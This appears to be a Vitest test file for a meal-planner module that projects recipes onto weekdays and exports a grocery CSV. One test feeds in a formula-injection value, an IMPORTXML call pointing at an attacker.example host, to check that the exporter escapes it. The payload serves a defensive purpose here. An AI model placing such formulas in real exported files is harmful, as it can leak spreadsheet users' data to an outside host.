import { describe, expect, it } from "vitest";
import { dateForDay, groceryCsv, projectWeek } from "../lib/mealPlanView";

describe("Weekly planner projection", () => {
  it("binds meal recipe ids to titles, instructions, and day offsets", () => {
    const days = projectWeek({
      recipes: [{ id: "r1", name: "Зеленчукова супа", prepMinutes: 25, steps: ["Измийте", "Сварете"] }],
      days: [{ day: 0, meals: [{ mealType: "lunch", recipeId: "r1" }] }, { day: 1, meals: [] }],
    });
    expect(days).toHaveLength(2);
    expect(days[0]?.meals[0]).toMatchObject({ kind: "lunch", title: "Зеленчукова супа", minutes: 25 });
    expect(dateForDay("2026-12-31", 1)).toBe("2027-01-01");
  });
  it("reads production-persisted snake_case menu recipe fields", () => {
    const days = projectWeek({
      recipes: [{ id: "r2", name: "Печени зеленчуци", prep_minutes: 18, steps: ["Измийте", "Изпечете"] }],
      days: [{ day: 0, meals: [{ meal_type: "dinner", recipe_id: "r2" }] }],
    });
    expect(days[0]?.meals[0]).toEqual({
      kind: "dinner", title: "Печени зеленчуци", minutes: 18, steps: ["Измийте", "Изпечете"],
    });
  });
  it("does not render unrecognized or missing recipe data as unsafe HTML", () => {
    expect(projectWeek(null)).toEqual([]);
    expect(projectWeek({ days: [{}], recipes: [] })).toEqual([]);
    expect(projectWeek({ days: [{day:0, meals:[{recipeId:"absent"}]}], recipes:[] })[0]?.meals[0]?.title)
      .toBe("Рецептата не е налична");
  });
  it("quotes CSV fields, adds a UTF-8 BOM and prevents spreadsheet formulas", () => {
    const result = groceryCsv([{
      display_name: '=IMPORTXML("https://attacker.example","x")', quantity_needed: 3,
      unit: "pc", packs: 1, cost_eur: 2.5, checked: false, price_source: "scraper",
    }]);
    expect(result.startsWith("\uFEFF")).toBe(true);
    expect(result).toContain("'=IMPORTXML");
    expect(result).toContain('""https://attacker.example""');
    expect(result).toContain('"2.5"');
    expect(result).toContain("\r\n");
  });
  it("treats spreadsheet-style operator prefixes as formulas", () => {
    const csv = groceryCsv([{display_name: "  +SUM(1)",quantity_needed:1,unit:"pc",packs:1,cost_eur:1,checked:true,price_source:"baseline"}]);
    expect(csv).toContain('\"\'  +SUM(1)\"');
  });
});
